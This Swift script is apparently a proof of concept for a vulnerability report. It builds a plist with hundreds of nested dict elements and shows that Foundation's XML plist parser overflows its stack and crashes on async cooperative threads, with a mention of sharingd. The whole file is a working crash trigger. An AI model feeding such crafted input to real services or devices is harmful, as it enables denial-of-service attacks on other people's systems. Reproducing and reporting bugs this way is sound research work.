// foundation_crash_test.swift
// Demonstrates that Foundation XMLPlistScanner.scanDict() stack overflow
// occurs on cooperative (async) threads, not just in sharingd.
//
// Usage: swift foundation_crash_test.swift [depth]
// Default depth: 300 (crashes on cooperative thread)

import Foundation

func generateNestedPlist(depth: Int) -> Data {
    var parts = [String]()
    parts.append("<?xml version=\"1.0\" encoding=\"UTF-8\"?>")
    parts.append("<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">")
    parts.append("<plist version=\"1.0\">")
    for i in 0..<depth {
        parts.append("<dict><key>k\(i)</key>")
    }
    parts.append("<string>trigger</string>")
    for _ in 0..<depth {
        parts.append("</dict>")
    }
    parts.append("</plist>")
    return parts.joined(separator: "\n").data(using: .utf8)!
}

// Parse on main thread (8MB stack — should succeed)
func testMainThread(depth: Int) {
    print("[\(depth)] Main thread (8MB stack): ", terminator: "")
    let data = generateNestedPlist(depth: depth)
    do {
        let decoder = PropertyListDecoder()
        let _ = try decoder.decode([String: AnyCodable].self, from: data)
        print("OK (parsed successfully)")
    } catch {
        // PropertyListDecoder may throw for our test type, but the point is
        // it doesn't crash. Try PropertyListSerialization instead.
        do {
            let obj = try PropertyListSerialization.propertyList(
                from: data, options: [], format: nil)
            print("OK (parsed as \(type(of: obj)))")
        } catch {
            print("Parse error (but no crash): \(error.localizedDescription)")
        }
    }
}

// Parse on cooperative thread (~512KB stack — should crash at ~200 depth)
func testCooperativeThread(depth: Int) async {
    print("[\(depth)] Cooperative thread (~512KB stack): ", terminator: "")
    fflush(stdout)
    let data = generateNestedPlist(depth: depth)
    do {
        let obj = try PropertyListSerialization.propertyList(
            from: data, options: [], format: nil)
        print("OK (parsed as \(type(of: obj)))")
    } catch {
        print("Parse error (but no crash): \(error.localizedDescription)")
    }
}

// Wrapper for Codable — not strictly needed but included for completeness
struct AnyCodable: Codable {
    init(from decoder: Decoder) throws {
        // Just attempt to decode as a dictionary
        let container = try decoder.singleValueContainer()
        let _ = try container.decode([String: String].self)
    }
    func encode(to encoder: Encoder) throws {}
}

// Main
let depth = CommandLine.arguments.count > 1 
    ? Int(CommandLine.arguments[1]) ?? 300 
    : 300

print("Foundation XMLPlistScanner Stack Overflow Test")
print("==============================================")
print("Depth: \(depth) nested <dict> elements")
print("macOS: \(ProcessInfo.processInfo.operatingSystemVersionString)")
print()

// Test 1: Main thread (should NOT crash)
print("--- Test 1: Main thread ---")
testMainThread(depth: depth)
print()

// Test 2: Cooperative thread (SHOULD crash at depth >= ~200)
print("--- Test 2: Cooperative thread (async) ---")
print("If depth >= ~200, expect SIGBUS crash below...")
fflush(stdout)

// Use Task to run on cooperative thread pool
await testCooperativeThread(depth: depth)

print()
print("If you see this, no crash occurred at depth \(depth).")
